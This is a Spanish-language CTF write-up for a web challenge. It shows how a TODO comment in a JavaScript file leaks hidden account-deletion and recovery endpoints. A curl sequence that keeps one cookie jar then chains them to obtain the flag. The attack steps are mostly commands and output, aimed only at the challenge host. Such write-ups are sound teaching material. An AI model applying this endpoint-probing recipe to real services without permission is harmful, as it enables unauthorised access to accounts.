# Tabadabort

**Categoría:** Web · **Objetivo:** `http://tabadabort.challs.crate.nu` · **Puntos:** 1000

La temática es "método HTTP poco común". En la web principal hay un "Mi Cuenta", pero mirando `/app.js` dejaron un comentario `TODO` cantando dos rutas del backend que ya están vivas aunque no salgan en la UI:
- `DELETE /api/users/me` (borra la cuenta temporalmente y devuelve un `recovery_id`).
- `GET /api/recovery/<recovery_id>` (recupera la cuenta y suelta la flag).

## 1. El detalle de las cookies (`instance` + `session`)

Si llamas a `GET /api/recovery/<id>` desde otra sesión distinta, el servidor te tira `404 Invalid or expired recovery token` porque la cookie rotatoria `instance` queda atada a quien lanzó el `DELETE`. Así que todo tiene que ir con el mismo `cookies.txt` (o un `requests.Session()`).

![Terminal transparente (fondo waifu): flujo DELETE y recuperación con cookies.txt](/capturas/waifu_cyber.jpg)

```console
~/ctf/tabadabort $ curl -s http://tabadabort.challs.crate.nu/app.js | grep -A2 -i "TODO"
// TODO(dev): hold off on wiring up the "Delete account" button...
// Backend's already live though -- DELETE grace period via GET /api/recovery/ with recovery id

~/ctf/tabadabort $ BASE=http://tabadabort.challs.crate.nu
~/ctf/tabadabort $ curl -s -c cookies.txt "$BASE/" -o /dev/null
~/ctf/tabadabort $ curl -s -b cookies.txt -c cookies.txt "$BASE/api/users/me" -o /dev/null
~/ctf/tabadabort $ RCV=$(curl -s -b cookies.txt -c cookies.txt -X DELETE "$BASE/api/users/me" | grep -o 'RCV-[A-F0-9]*')
~/ctf/tabadabort $ echo "recovery_id = $RCV"
recovery_id = RCV-93A5C8BF29
~/ctf/tabadabort $ curl -s -b cookies.txt "$BASE/api/recovery/$RCV"
{"flag":"cratectf{...}","message":"Account successfully recovered."}
```

## Comprobación

Confirmado en plataforma: lanzando `DELETE` y recuperando en la misma sesión devuelve la flag.
